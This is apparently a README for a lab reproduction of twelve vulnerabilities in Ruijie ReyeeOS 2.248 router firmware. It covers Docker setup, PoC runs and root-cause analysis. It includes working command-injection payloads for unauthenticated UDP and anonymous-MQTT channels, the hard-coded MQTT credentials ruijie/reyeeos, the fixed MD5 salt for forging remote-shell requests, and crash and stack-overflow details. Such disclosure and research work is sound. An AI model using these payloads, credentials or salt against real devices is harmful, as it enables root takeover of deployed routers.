# Ruijie ReyeeOS 2.248 漏洞复现（CVE-2026-151156 / CVE-2024-52324 / CVE-2024-47791 / CVE-2024-45722 / 无 CVE 的 eap 0x61 SH / 无 CVE 的 eap 0x50 setip / 无 CVE 的 eap 0x62 空 payload DoS / 无 CVE 的 MQTT networkId / 无 CVE 的 MQTT shreq / 无 CVE 的 eap 0x50 短 payload 越界读 / 无 CVE 的 MQTT groupid / 无 CVE 的 MQTT ecap_start 栈溢出）

固件：RG-EG105G-V2，ReyeeOS 2.248（`EG_3.0(1)B11P248`，MIPS32 LE）。
十二个漏洞（7 个 root RCE + 1 个信息泄露 + 1 个弱凭据 + 2 个 DoS 崩溃 + 1 个越界读）都在同一个交付镜像里，用同一份原样 rootfs 复现。

| CVE | 组件 | 攻击面 | 结论 | 证据 |
|---|---|---|---|---|
| CVE-2026-151156 | `easydisc.elf`（Easydisc SON EasyDiscovery） | 未认证 UDP/43562（esw hello，`networkId`） | **PASS** — root 命令执行 | `evidence/CVE-2026-151156.pcap`（6 帧） |
| CVE-2024-52324 | `mqtt.elf` + 厂商 `mosquitto` | 未认证 TCP/1883 MQTT（匿名发布 `sys/001/AP/<dev>/<serial>/upgrade`） | **PASS** — root 命令执行 | `evidence/CVE-2024-52324.pcap`（28 帧） |
| **无公开 CVE**（MQTT `networkId` → `ubus networkid_event` 命令串注入，文件名借 CVE-2024-52324 编号，见报告声明） | `mqtt.elf` + 厂商 `mosquitto` | 未认证 TCP/1883 MQTT（匿名发布 `sys/001/AP/AC/AC/networkId`） | **PASS** — root 命令执行 | `evidence/CVE-2024-52324-netid.pcap`（48 帧） |
| **无公开 CVE**（MQTT `shreq` 固定盐 MD5 + `cmd` → `popen`/`system`，文件名借 CVE-2024-52324 编号，见报告声明） | `mqtt.elf` + 厂商 `mosquitto` | 未认证 TCP/1883 MQTT（匿名发布 `sys/001/AP/+/<serial>/shreq`） | **PASS** — root 命令执行（`shrsp` 回包也是 root 输出） | `evidence/CVE-2024-52324-shreq.pcap`（53 帧） |
| **无公开 CVE**（MQTT `groupid` 的 `msg.groupId` → `mqlink status_notify` / `group_change` 命令串注入，文件名借 CVE-2024-52324 编号，见报告声明） | `mqtt.elf` + 厂商 `mosquitto` | 未认证 TCP/1883 MQTT（匿名发布 `sys/001/AP/0/<serial>/groupid`） | **PASS** — root 命令执行 | `evidence/CVE-2024-52324-groupid.pcap`（62 帧） |
| **无公开 CVE**（MQTT `sys/FFFF/ecap_start` 原始载荷无边界 `memcpy` 栈溢出 → 覆盖 saved `$ra`，文件名借 CVE-2024-52324 编号，见报告声明） | `mqtt.elf` + 厂商 `mosquitto` | 未认证 TCP/1883 MQTT（匿名发布 `sys/FFFF/ecap_start`，载荷 ≥ 32 字节） | **PASS** — 一条 300 字节 PUBLISH 打挂 `mqtt.elf`（SIGSEGV，qemu signal 11 + core，`$ra` = 0x43434343；**潜在 RCE 未做**） | `evidence/CVE-2024-52324-ecap.pcap`（88 帧） |
| CVE-2024-47791 | 厂商 `mosquitto` + `mqtt.elf` | 未认证 TCP/1883 MQTT（匿名通配符订阅 `#`） | **PASS** — 设备 inform/master 消息泄露 | `evidence/CVE-2024-47791.pcap`（16 帧） |
| CVE-2024-45722 | `mqtt.elf` + 厂商 `mosquitto` | MQTT 凭据写死在 `mqtt.elf`（`ruijie` / `reyeeos`） | **PASS** — 强制认证 broker 接受该凭据、错误密码被拒；设备自身以 `u'ruijie'` CONNACK (0,0) | `evidence/CVE-2024-45722.pcap`（36 帧） |
| **无公开 CVE**（Easydisc eap 0x61 SH，文件名借 CVE-2026-151156 编号，见报告声明） | `easydisc.elf` | 未认证 UDP/43561（eap，`msg_type=0x61` + JSON `cmd`） | **PASS** — root 命令执行 | `evidence/CVE-2026-151156-sh61.pcap`（6 帧） |
| **无公开 CVE**（Easydisc eap 0x30 merge + 0x50 setip，文件名借 CVE-2026-151156 编号，见报告声明） | `easydisc.elf` | 未认证 UDP/43561（eap，`msg_type=0x30` 降角色 + `0x50` bcast 单引号注入） | **PASS** — root 命令执行 | `evidence/CVE-2026-151156-setip.pcap`（3 帧） |
| **无公开 CVE**（Easydisc eap 0x62 SH RSP 空 payload NULL 解引用，文件名借 CVE-2026-151156 编号，见报告声明） | `easydisc.elf` | 未认证 UDP/43561（eap，`msg_type=0x62` + 460 字节头/无 payload） | **PASS** — 一条包打挂守护进程（SIGSEGV，qemu signal 11 + core） | `evidence/CVE-2026-151156-sh62.pcap`（2 帧：对照 + 攻击） |
| **无公开 CVE**（Easydisc eap 0x50 setip 忽略 payload 长度 → 堆越界读，文件名借 CVE-2026-151156 编号，见报告声明） | `easydisc.elf` | 未认证 UDP/43561（eap，`msg_type=0x30` merge + `0x50` 短 payload <16） | **PASS** — 越界读（低危，信息泄露到 `dev_config` 命令串与日志；**非 RCE**） | `evidence/CVE-2026-151156-oob.pcap`（5 帧：guard + merge + 短 payload + merge + 16B 对照） |

## 导航

| 文件 | 内容 |
|---|---|
| `REPORT-CVE-2026-151156.md` | CVE-2026-151156 完整报告（协议字段、根因、Docker 环境、复现、证据、边界） |
| `REPORT-CVE-2024-52324.md` | CVE-2024-52324 完整报告（MQTT 主题与载荷、`system()` sink、匿名 broker、lab fixture、证据） |
| `REPORT-CVE-2024-47791.md` | CVE-2024-47791 完整报告（匿名通配符订阅、泄露的 inform/master 消息、旁证 CVE-2024-45722 硬编码凭据） |
| `REPORT-CVE-2024-45722.md` | CVE-2024-45722 完整报告（`mqtt.elf` 硬编码 `ruijie`/`reyeeos`、强制认证 broker 验证、PCAP、边界） |
| `REPORT-CVE-2024-52324-netid.md` | **无公开 CVE**：MQTT `networkId` 命令注入报告（命名借用声明、处理链、复现、证据） |
| `REPORT-CVE-2024-52324-shreq.md` | **无公开 CVE**：MQTT `shreq` 远程命令执行报告（固定盐 MD5、两条执行分支、复现、证据） |
| `REPORT-CVE-2024-52324-groupid.md` | **无公开 CVE**：MQTT `groupid` 命令注入报告（16 字节上限、`status_notify` / `group_change` 两条 sink、复现、证据） |
| `REPORT-CVE-2024-52324-ecap.md` | **无公开 CVE**：MQTT `ecap_start` 栈缓冲区溢出报告（栈布局、core 寄存器、复现、证据；DoS + saved `$ra` 可控） |
| `REPORT-CVE-2026-151156-sh61.md` | **无公开 CVE**：eap `msg_type=0x61` SH 命令注入报告（命名借用声明、协议、复现、证据） |
| `REPORT-CVE-2026-151156-setip.md` | **无公开 CVE**：eap `msg_type=0x30` merge + `0x50` set tmp IP 命令注入报告（命名借用声明、角色守卫、复现、证据） |
| `REPORT-CVE-2026-151156-sh62.md` | **无公开 CVE**：eap `msg_type=0x62` SH RSP 空 payload NULL 解引用 → 守护进程崩溃（DOS）报告（命名借用声明、根因、core 实证、复现、证据） |
| `REPORT-CVE-2026-151156-oob.md` | **无公开 CVE**：eap `msg_type=0x50` 短 payload 堆越界读报告（命名借用声明、根因、缓冲区算术、复现、证据；低危） |
| `poc/cve-2026-151156.py` | UDP/43562 esw hello 注入 PoC；末行输出 `REPRO_VERDICT: PASS\|FAIL` |
| `poc/cve-2026-151156-sh61.py` | UDP/43561 eap 0x61 SH 命令注入 PoC（含对照帧）；末行 `REPRO_VERDICT` |
| `poc/cve-2026-151156-setip.py` | UDP/43561 eap 0x30 merge + 0x50 setip 注入 PoC（含 pre-merge 对照帧）；末行 `REPRO_VERDICT` |
| `poc/cve-2026-151156-sh62.py` | UDP/43561 eap 0x62 空 payload NULL 解引用 DoS PoC（带 `{}` 对照帧；**会打挂守护进程**）；末行 `REPRO_VERDICT` |
| `poc/cve-2026-151156-oob.py` | UDP/43561 eap 0x30 merge + 0x50 短 payload（9 字节）越界读 PoC（含 master 守卫对照 + 16 字节 payload 对照）；末行 `REPRO_VERDICT` |
| `poc/cve-2024-52324.py` | MQTT upgrade 主题注入 PoC（自动 prepare broker/mqtt.elf，幂等重试）；末行 `REPRO_VERDICT` |
| `poc/cve-2024-47791.py` | MQTT 匿名通配符订阅 PoC（无 docker 依赖，纯网络）；末行 `REPRO_VERDICT` |
| `poc/cve-2024-45722.py` | MQTT 硬编码凭据 PoC（读 `mqtt.elf` 字符串 + 强制认证 broker 对照 + 设备自身认证日志）；末行 `REPRO_VERDICT` |
| `poc/cve-2024-52324-netid.py` | MQTT `networkId` 注入 PoC（自动 prepare，匿名连接 + 对照）；末行 `REPRO_VERDICT` |
| `poc/cve-2024-52324-shreq.py` | MQTT `shreq` 命令执行 PoC（自动 prepare，匿名连接 + 无前缀对照 + `shrsp` 回包）；末行 `REPRO_VERDICT` |
| `poc/cve-2024-52324-groupid.py` | MQTT `groupid` 注入 PoC（自动 prepare，匿名连接 + 对照 + 第二条消息触发 `group_change` 旧值 sink）；末行 `REPRO_VERDICT` |
| `poc/cve-2024-52324-ecap.py` | MQTT `ecap_start` 栈溢出 DoS PoC（重启 mqtt.elf 捕获 stderr；1 字节对照 + 300 字节攻击；**会打挂 mqtt.elf**）；末行 `REPRO_VERDICT` |
| `evidence/CVE-2026-151156.pcap` | dumpcap 抓包（宿主 `any`，`udp port 43562`） |
| `evidence/CVE-2026-151156-sh61.pcap` | dumpcap 抓包（宿主 `any`，`udp port 43561`，对照 + 攻击各 3 帧） |
| `evidence/CVE-2026-151156-setip.pcap` | dumpcap 抓包（宿主 `any`，`udp port 43567`，3 帧：对照 0x50 / merge 0x30 / 攻击 0x50） |
| `evidence/CVE-2026-151156-sh62.pcap` | dumpcap 抓包（宿主 `any`，`udp port 43567`，2 帧：对照 0x62 带 `{}` payload / 攻击 0x62 无 payload） |
| `evidence/CVE-2026-151156-oob.pcap` | dumpcap 抓包（宿主 `any`，`udp port 43565`，5 帧：守卫 0x50 / merge 0x30 / 短 payload 0x50 / merge 0x30 / 16 字节对照 0x50） |
| `evidence/CVE-2024-52324.pcap` | dumpcap 抓包（宿主 `any`，`tcp port 18831`） |
| `evidence/CVE-2024-47791.pcap` | dumpcap 抓包（宿主 `any`，`tcp port 18835`，匿名 CONNECT/SUBSCRIBE + 泄露 PUBLISH） |
| `evidence/CVE-2024-45722.pcap` | dumpcap 抓包（宿主 `any`，`tcp port 18835`，CONNECT ruijie/reyeeos → CONNACK 00，错密码 → CONNACK 05） |
| `evidence/CVE-2024-52324-netid.pcap` | dumpcap 抓包（宿主 `any`，`tcp port 18832`，48 帧：探活 + 对照良性 networkId + 注入） |
| `evidence/CVE-2024-52324-shreq.pcap` | dumpcap 抓包（宿主 `any`，`tcp port 18832`，53 帧：探活 + 无 MD5 前缀对照 + 攻击帧 + `shrsp` 回包） |
| `evidence/CVE-2024-52324-groupid.pcap` | dumpcap 抓包（宿主 `any`，`tcp port 18833`，62 帧：探活 + 对照 + 注入 + 第二条消息） |
| `evidence/CVE-2024-52324-ecap.pcap` | dumpcap 抓包（宿主 `any`，`tcp port 18833`，88 帧：6 组 prepare 探活 + 1 字节对照 PUBLISH + 300 字节攻击 PUBLISH） |
| `evidence/SHA256SUMS` | 十二个 PCAP 的 sha256（`cd evidence && sha256sum -c SHA256SUMS` 可验） |

## 快速复现

```bash
# 1. 载入镜像 tar（交付的 tar 在 ~/ai 下；镜像名按内部约定，用现查避免硬编码）
docker load -i <交付的 tar 文件>
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':2.248$' | head -1)

# 2. CVE-2026-151156：起容器（容器内自带 netns；--privileged 只用于建 dummy br-wan 与挂 proc/dev）
docker run -d --name reyee-easydisc --privileged \
    -p 127.0.0.1:43562:43562/udp -p 127.0.0.1:43561:43561/udp "$IMG"

# 等日志出现 READY（守护进程已监听 UDP/43561 + 43562）并进入 ACP 状态（约 8 秒）
docker logs -f reyee-easydisc | grep -m1 'READY: easydisc'

# 跑 PoC（对照 + 注入 + 断言证据）
python3 poc/cve-2026-151156.py --target 127.0.0.1:43562 --container reyee-easydisc
# 期望末行：
# REPRO_VERDICT: PASS unauthenticated UDP/43562 esw hello -> root system() command injection; /tmp/P.<nonce> = 'uid=0(root) gid=0(root) groups=0(root)'

# 同一容器、同一个守护进程的另一个未认证 RCE：eap 0x61 SH 命令（无公开 CVE）
python3 poc/cve-2026-151156-sh61.py --target 127.0.0.1:43561 --container reyee-easydisc
# 期望末行：
# REPRO_VERDICT: PASS unauthenticated UDP/43561 eap 0x61 SH command -> root execution; /tmp/SH.<nonce> = 'uid=0(root) ...'

# 同一端口的第三个未认证 RCE：eap 0x30 merge（角色降级）+ 0x50 setip（bcast 单引号注入）
python3 poc/cve-2026-151156-setip.py --target 127.0.0.1:43561 --container reyee-easydisc
# 期望末行：
# REPRO_VERDICT: PASS unauthenticated UDP/43561 eap 0x30 merge -> role UNKNOWN, eap 0x50 setip shell injection -> root execution; /tmp/SET.<nonce> = 'uid=0(root) ...'

# 同一端口的一个低危缺陷（无公开 CVE）：eap 0x50 短 payload（<16 字节）→ bcast 越过堆分配读
python3 poc/cve-2026-151156-oob.py --target 127.0.0.1:43561 --container reyee-easydisc
# 期望末行：
# REPRO_VERDICT: PASS unauthenticated UDP/43561 eap 0x50 short payload (len=9 < 16) -> bcast pointer 6 bytes past the payload allocation end read OOB heap bytes into system()/dev_config cmd and log; bcast=b'\xa9\x01' (hex a901) vs payload_len=16 control bcast=""; daemon alive

# 最后（会把守护进程打挂，所以放在其它 easydisc PoC 之后）：eap 0x62 空 payload NULL 解引用 DoS
python3 poc/cve-2026-151156-sh62.py --target 127.0.0.1:43561 --container reyee-easydisc
# 期望末行：
# REPRO_VERDICT: PASS unauthenticated UDP/43561 eap 0x62 empty-payload frame (len=476) -> payload ptr NULL -> json_tokener_parse(NULL) SEGV in libjson-c; easydisc.elf dead in 0.1s, qemu signal 11 (daemon.out 0->1)

# 3. CVE-2024-52324：起容器，把容器的 1883 映射到宿主
docker run -d --name reyee-mqtt --privileged -p 127.0.0.1:18831:1883 "$IMG"

# 直接跑 PoC：它会自动等 easydisc 就绪、打 tipcInst=0 fixture、起厂商 mosquitto 与 mqtt.elf，
# 再匿名连接并发布 upgrade 主题（全新容器约 30–60 秒，已就绪容器约 1 秒）
python3 poc/cve-2024-52324.py --target 127.0.0.1:18831 --container reyee-mqtt
# 期望末行：
# REPRO_VERDICT: PASS anonymous MQTT upgrade-topic url -> root system() command injection; /tmp/MQ.<nonce> = 'uid=0(root) ...'

# 4. CVE-2024-47791：同上容器（broker + mqtt.elf 已由上一步准备好），匿名通配符订阅
python3 poc/cve-2024-47791.py --target 127.0.0.1:18831 --timeout 60
# 期望末行：
# REPRO_VERDICT: PASS unauthenticated MQTT wildcard subscription received device message on sys/FFFF/master (... bytes)

# 5. CVE-2024-45722：同上容器（会临时起一个强制认证的厂商 mosquitto 1.5.9 验证硬编码凭据，
#    并把 tipcInst=0 fixture + 重启 mqtt.elf 让设备自己认证；最坏 3 轮重试）
python3 poc/cve-2024-45722.py --target 127.0.0.1:18831 --container reyee-mqtt
# 期望末行：
# REPRO_VERDICT: PASS hard-coded MQTT credential ruijie/reyeeos found in mqtt.elf (offsets 0x68ec4/0x68ecc); auth-enforced broker log shows device authenticated with u'ruijie' and CONNACK (0,0); wrong password -> CONNACK rc=5

# 6. 同一容器：MQTT networkId 命令注入（无公开 CVE）
python3 poc/cve-2024-52324-netid.py --target 127.0.0.1:18831 --container reyee-mqtt
# 期望末行：
# REPRO_VERDICT: PASS anonymous MQTT sys/001/AP/AC/AC/networkId msg.networkId -> ubus networkid_event shell injection -> root; /tmp/NET.<nonce> = 'uid=0(root) ...'; mqtt.log 'exec cmd' line with injected networkId present

# 7. 同一容器：MQTT shreq 远程命令执行（无公开 CVE；固定盐 MD5 帧）
python3 poc/cve-2024-52324-shreq.py --target 127.0.0.1:18831 --container reyee-mqtt
# 期望末行：
# REPRO_VERDICT: PASS anonymous MQTT sys/001/AP/0/LABSN0000001/shreq MD5(SALT||json)||json -> cmd popen() -> root; /tmp/SHRQ.<nonce> = 'uid=0(root) ...'; shrsp rbuf = 'uid=0(root) ...'

# 8. 同一容器：MQTT groupid 命令注入（无公开 CVE；groupId ≤16 字节的短注入）
python3 poc/cve-2024-52324-groupid.py --target 127.0.0.1:18831 --container reyee-mqtt
# 期望末行：
# REPRO_VERDICT: PASS anonymous MQTT sys/001/AP/0/LABSN0000001/groupid msg.groupId -> mqlink status_notify / group_change shell injection -> root; /tmp/G<nonce> = 'uid=0(root) ...'; mqtt.log status_notify + group_change lines carry the injected groupId

# 9. 最后（会打挂 mqtt.elf，所以放在 MQTT 各 PoC 之后）：MQTT sys/FFFF/ecap_start 栈溢出 DoS（无公开 CVE）
python3 poc/cve-2024-52324-ecap.py --target 127.0.0.1:18831 --container reyee-mqtt
# 期望末行：
# REPRO_VERDICT: PASS anonymous MQTT sys/FFFF/ecap_start 300-byte payload -> ecap_start handler 0x411c78 memcpy into 28-byte stack buffer overwrites saved $ra -> SIGSEGV; mqtt.elf dead in 0.1s, qemu signal 11 in /fw/tmp/mqtt_ecap_out.log, new core ..., log 'recv start msg: (67)'
```

## 要点

- **CVE-2026-151156**：校验 = 固定盐 `MD5(SALT||body)`（盐写死在固件里，等于没有）。
  `networkId`（帧头 +0x150，33 字节槽）进入 `dev_sta … fromNetworkId:"%s" …` 的单引号
  里整串交给 `system()`；`'; <cmd> #` ≤32 字节即可越出。
- **CVE-2024-52324**：`mqtt.elf` 订阅 `sys/001/AP/+/<serial>/upgrade`，把 `msg.url`
  拼进 `curl -L -k '<url><fileName>' -o ...` 后交 `system()`。厂商 mosquitto 1.5.9 的
  配置只有 `max_connections 33`，默认允许匿名 → 能连 1883 就能发消息 → root。
- **lab fixture（不是漏洞）**：qemu-user 缺厂商 `rgtipc` 内核模块，`mqtt.elf` 会一直试
  TIPC 连不上；PoC 把 `/fw/tmp/easydisc/master.json` 的 `tipcInst` 改成 0 让它走自己的
  TCP 分支。镜像 entrypoint 不自动起 mosquitto/mqtt.elf，由 PoC prepare 用 `docker exec -d`
  拉起厂商原二进制（原配置）。详见 `REPORT-CVE-2024-52324.md` §3/§6。
- 以上 PASS 都有可复核证据（按各自报告所列组合：设备根文件系统里 `uid=0(root)` 的
  证明文件、设备日志行、`shrsp` 回包原文、真实 PCAP）；不是以接口可达或 HTTP 200 判定。
- **CVE-2024-47791**：匿名订阅 `#` 即可收到设备 `sys/FFFF/master` /
  `sys/001/AP/+/+/inform` 消息（序列号、MAC、型号、固件版本、networkId 等）。
- **CVE-2024-45722**：`mqtt.elf` 里写死 MQTT 用户名 `ruijie` / 密码 `reyeeos`（明文，
  文件偏移 `0x68ec4`/`0x68ecc`，就在 `mosquitto_new() success` / `set user/passwd …`
  串块里），每台设备一样。厂商默认 broker 匿名（见 47791/52324），所以 PoC 用厂商原版
  mosquitto 1.5.9 起强制认证实例（`allow_anonymous false` + `password_file` 只放
  `ruijie:reyeeos` 哈希）：`ruijie`/`reyeeos` → CONNACK 0x00，错密码 → CONNACK 0x05，
  设备自己的 `mqtt.elf` 也以 `u'ruijie'` 拿到 CONNACK (0,0)。
- **无 CVE 的 MQTT networkId**：`mqtt.elf` 作为网络 master 订阅
  `sys/001/AP/AC/AC/networkId`（0x469888）；消息回调（0x4324ac）解析 `msg.networkId`，
  与已存值不同时 0x4317e0 用 `snprintf(buf,0x100,"ubus -t 3 send %s '{\"networkId\":\"%s\"}' &",…)`
  拼命令并 `system()`（0x4318c0，GOT 0x480058）。`networkId` 在单引号内无过滤，
  `x';/usr/bin/id>/tmp/NET.<nonce>;#` 即越出；`cfg_set_networkId` 的 0x21 长度检查被
  调用方忽略，69 字节照走。日志有 `mqtt [network] exec cmd: ubus …` 行。
- **无 CVE 的 MQTT shreq**：`mqtt.elf` 订阅 `sys/001/AP/+/<serial>/shreq`，handler
  @0x454404 要求帧为 `MD5(SALT||json)||json`，盐是固件内固定 32 字节
  `03251584460325158446032515845600`（0x46aaa8，`utils_check_md5` @0x43d194/0x43d090）。
  JSON `cmd` 必需、`sn` 可选：无 `sn` → `exec_cmd_task` 的 `system()`（0x44b43c）；
  有 `sn` → `popen(cmd,"r")`（0x43c618）并把 stdout 发到 `sys/001/AP/0/<sn>/shrsp`
  （回包 `{"mid":…,"sn":…,"rbuf":"uid=0(root) …"}`）。匿名 broker 可直接发布。
- **无 CVE 的 eap 0x50 setip**：`eap_disc_handle_setip_msg` 先判 `role_is_master(g_disc[0])`，
  master 角色（ACP/ACG/AC/ACW/MASTER）直接丢包；先发一条 `0x30` merge 报文让
  `role_get_default_role()` 把角色改成 `UNKNOWN(9999)`（约 6 秒窗口），再发 `0x50`
  setip 报文（payload 16B ip + bcast 字符串）。bcast 在 `dev_config … '…"bcast":"%s"…'`
  的单引号里，放 `'` 闭引号即可 `;` 接命令 → `disc_commit_tmp_ip` 的 `system()` 以 root 执行。
- **无 CVE 的 eap 0x62 空 payload DoS**：eap 分发器在报文 ≤460 字节（`len < 0x1CD`，没有
  payload）时把 payload 指针/长度都置 0（`sw $zero, 0x30($fp)` / `0x34($fp)`）；`msg_type=0x62`
  的处理函数 `sh_handle_sh_rsp` @0x427838 **不判空**，直接把 NULL 交给 `json_tokener_parse`
  → libjson-c 0x3eb8 `lbu $v0, ($s1)`（`$s1=0`）SIGSEGV。一条 476 字节的未认证 UDP 包
  （16 字节 MD5 前缀 + 460 字节头）打挂 `easydisc.elf`：`/proc` 里进程消失、
  `daemon.out` 新增 `qemu: uncaught target signal 11 (Segmentation fault) - core dumped`、
  落 25 MB core（EPC 在 libjson-c，栈回溯 `eap_msg_handle → sh_handle_sh_rsp`）。同端口
  0x61（`sh_handle_sh` @0x427d04）有判空不崩，0x10/0x11/0x12/0x20/0x30/0x40 以及 merge
  后的 0x50/0x51 空 payload 也都不崩（9/9 存活）。
- **无 CVE 的 eap 0x50 短 payload 越界读（低危，非 RCE）**：
  `eap_disc_handle_setip_msg` @0x40be68 把 payload_len 存进 `0x3c($fp)`（0x40be94）后
  **从未读回**，无条件把 `payload_ptr+0x10` 当 `bcast` C 字符串传给 `disc_commit_tmp_ip`
  @0x42fdc0。收包分配 = `461 + payload_len` 字节（`utils_malloc(frame_len-15)`），payload
  在偏移 460，`bcast` 在偏移 476：`payload_len` 1..15 时 `bcast` 指针落在堆分配之外
  （len=9 → 越界 6 字节），`snprintf` 的 `%s` 读到首个 NUL，把越界堆字节拼进
  `dev_config … "bcast":"%s" …` 日志/`system()` 命令串。实测 len=9 读到 `0xa9 0x01`；
  len=16 时 `bcast` 正好落在收包写入的 NUL → `bcast":""`（对照）。前置同 setip：
  `0x30` merge 把 role 降到 UNKNOWN 后发 `0x50`。守护进程不崩；只算越界读/信息泄露。
- **无 CVE 的 MQTT groupid**：`mqtt.elf` 订阅 `sys/001/AP/+/<serial>/groupid`（0x467e64）；
  handler 0x4218d8 解析 `msg.groupId` / `msg.groupName`，setter 0x4053e4 只查非空 +
  `strlen<0x11`（≤16 字节，`sltiu $v0,$v0,0x11` @0x405434），无字符过滤。16 字节内
  `';id>/tmp/G<3hex>;#` 即可越出单引号。两条 sink：dm
  `ubus -t 3 call mqlink status_notify '{…"lgid":"<groupId>"…}'` → `system()` @0x409398
  （一条消息即可）；group `dev_sta set -m group_change '{"networkId":"%s","groupId":"<旧值>"}' &`
  → `system()` @0x41e314（再发一条良性 groupId 让旧值=注入串被执行）。
- **无 CVE 的 MQTT ecap_start 栈溢出**：`mqtt.elf` 订阅 `sys/FFFF/ecap_start`（0x465858），
  原始载荷经 0x413c04 `memcpy(struct+0x10, data, len)` → ecap case 0 的 0x411c78：
  0x40 字节栈帧，缓冲 `$fp+0x20` 距 saved `$ra`（`$fp+0x3c`）仅 28 字节，
  `memcpy($fp+0x20, data, len)` @0x411cc4 无长度检查 → len ≥ 32 覆盖 saved `$ra`。
  300 字节 `'C'` 一条匿名 PUBLISH 打挂 `mqtt.elf`（0.1s 内死、qemu signal 11、core 里
  `$ra`/`$fp` = 0x43434343、EPC = 0x43434342）；1 字节 `'A'` 对照存活（日志
  `recv start msg: (65)` vs `(67)`）。栈上 `$ra` 可控 → 潜在 RCE（未做）。


